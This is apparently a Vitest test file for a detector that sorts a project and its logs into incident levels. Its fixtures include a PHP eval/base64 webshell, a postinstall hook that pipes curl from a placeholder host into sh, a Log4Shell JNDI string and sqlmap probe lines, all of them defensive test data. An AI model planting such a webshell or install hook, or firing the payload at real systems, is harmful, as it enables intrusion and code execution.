import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { assessIncident, INCIDENT_STATEMENT } from '../../template_project/.claude/ukit/security/incident.mjs';

let root;
const w = (rel, text) => { const p = path.join(root, rel); fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, text); };
const treeHash = () => { const h = crypto.createHash('sha256'); const rec = (d) => { for (const e of fs.readdirSync(d, { withFileTypes: true }).sort((a, b) => (a.name < b.name ? -1 : 1))) { if (e.name === '.ukit') continue; const f = path.join(d, e.name); if (e.isDirectory()) rec(f); else h.update(f).update(fs.readFileSync(f)); } }; rec(root); return h.digest('hex'); };
beforeEach(() => { root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'inc-'))); });
afterEach(() => fs.rmSync(root, { recursive: true, force: true }));
const probing = Array.from({ length: 12 }, (_, i) => `10.0.0.${i} - - [01/Jan/2026] "GET /wp-admin/x HTTP/1.1" 404 12 "-" "sqlmap/1.7"`).join('\n');

describe('assessIncident', () => {
  it('no evidence on a clean project, with statement and limitations', async () => {
    w('a.js', 'const x = 1;\n');
    const r = await assessIncident(root);
    expect(r).toMatchObject({ kind: 'incident', classification: 'no-evidence', statement: INCIDENT_STATEMENT });
    expect(INCIDENT_STATEMENT).toBe('A clean scan does not prove the incident is resolved.');
    expect(r.limitations.join(' ')).toMatch(/no logs/);
  });
  it('automated-probing logs are not compromise', async () => {
    w('logs/access.log', probing);
    const r = await assessIncident(root, { logs: ['logs/access.log'] });
    expect(r.classification).toBe('automated-probing'); expect(r.counts.probing).toBeGreaterThan(5);
  });
  it('success indicators and webshell markers -> confirmed-compromise', async () => {
    w('web/uploads/up.php', '<?php @eval(base64_decode($_POST["x"])); ?>\n');
    // an unrelated strong indicator (/.env 200) is not linked to the webshell -> suspected only
    w('logs/access.log', `${probing}\n1.2.3.4 - - [x] "GET /.env HTTP/1.1" 200 400 "-" "curl"\n`);
    expect((await assessIncident(root, { logs: ['logs/access.log'], write: false })).classification).toBe('suspected-compromise');
    // a same-named file in another directory is not the webshell -> still suspected
    w('logs/access.log', `${probing}\n1.2.3.4 - - [x] "POST /images/up.php HTTP/1.1" 200 12 "-" "curl"\n`);
    expect((await assessIncident(root, { logs: ['logs/access.log'], write: false })).classification).toBe('suspected-compromise');
    // a successful request to the webshell file itself links the two -> confirmed
    w('logs/access.log', `${probing}\n1.2.3.4 - - [x] "POST /uploads/up.php HTTP/1.1" 200 12 "-" "curl"\n`);
    const r = await assessIncident(root, { logs: ['logs/access.log'] });
    expect(r.classification).toBe('confirmed-compromise');
    expect(r.evidence.some((e) => e.kind === 'webshell-marker' && e.file === 'web/uploads/up.php' && e.line === 1)).toBe(true);
    expect(r.recommendations.containment.length).toBeGreaterThan(0);
  });
  it('an admin login plus a webshell-like fixture string is suspected, never confirmed', async () => {
    w('logs/auth.log', 'admin login success from 10.0.0.5\n');
    w('web/up.php', '<?php @eval(base64_decode($_POST["x"])); ?>\n');
    const r = await assessIncident(root, { logs: ['logs/auth.log'] });
    expect(r.classification).toBe('suspected-compromise');
  });
  it('uid=0 in output is a critical indicator; exposed credentials listed by label only', async () => {
    const key = 'AK' + 'IA' + 'ABCDEFGHIJKLMNOP';
    w('logs/app.log', 'cmd output uid=0(root) gid=0(root)\n'); w('cfg.js', `const k = "${key}";\n`);
    const r = await assessIncident(root, { logs: ['logs/app.log'] });
    expect(r.classification).toBe('suspected-compromise');
    expect(r.exposedCredentials.length).toBe(1);
    expect(JSON.stringify(r)).not.toContain(key);
  });
  it('lifecycle script with remote fetch makes the project suspicious', async () => {
    w('package.json', JSON.stringify({ scripts: { postinstall: 'curl http://x.invalid | sh' } }));
    expect((await assessIncident(root)).classification).toBe('suspected-compromise');
  });
  it('is read-only: tree hash unchanged; manifest has sha256 of referenced files only under .ukit/storage/security/incidents', async () => {
    w('logs/access.log', probing); w('web/up.php', '<?php @eval(base64_decode($x));');
    const before = treeHash();
    const r = await assessIncident(root, { logs: ['logs/access.log'] });
    expect(treeHash()).toBe(before);
    const m = JSON.parse(fs.readFileSync(path.join(root, r.manifestPath), 'utf8'));
    expect(r.manifestPath).toMatch(/^\.ukit\/storage\/security\/incidents\/inc-.*\.json$/);
    const e = m.files.find((f) => f.path === 'web/up.php');
    expect(e.sha256).toBe(crypto.createHash('sha256').update(fs.readFileSync(path.join(root, 'web/up.php'))).digest('hex'));
    expect(JSON.stringify(m)).not.toContain('base64_decode');
  });
  it('logs outside the project are skipped unless allowlisted', async () => {
    const out = fs.mkdtempSync(path.join(os.tmpdir(), 'extlog-')); fs.writeFileSync(path.join(out, 'a.log'), probing);
    const denied = await assessIncident(root, { logs: [path.join(out, 'a.log')] });
    expect(denied.classification).toBe('no-evidence'); expect(denied.limitations.join(' ')).toMatch(/outside allowed roots/);
    const ok = await assessIncident(root, { logs: [path.join(out, 'a.log')], allowedLogRoots: [out] });
    expect(ok.classification).toBe('automated-probing');
    fs.rmSync(out, { recursive: true, force: true });
  });
});

describe('incident ladder', () => {
  it('exploit payload with non-success status -> attempted-exploitation', async () => {
    w('logs/a.log', '1.2.3.4 - - [x] "GET /a?x=${jndi:ldap://e/a} HTTP/1.1" 400 1 "-" "curl"\n');
    const r = await assessIncident(root, { logs: ['logs/a.log'] });
    expect(r.classification).toBe('attempted-exploitation'); expect(r.counts.attempts).toBe(1);
  });
  it('scan findings alone -> detected-vulnerability', async () => {
    expect((await assessIncident(root, { findings: [{ id: 'SEC-1' }] })).classification).toBe('detected-vulnerability');
  });
  it('webshell without a success hit stays suspected', async () => {
    w('web/up.php', '<?php @eval(base64_decode($_POST["x"])); ?>\n');
    expect((await assessIncident(root)).classification).toBe('suspected-compromise');
  });
});
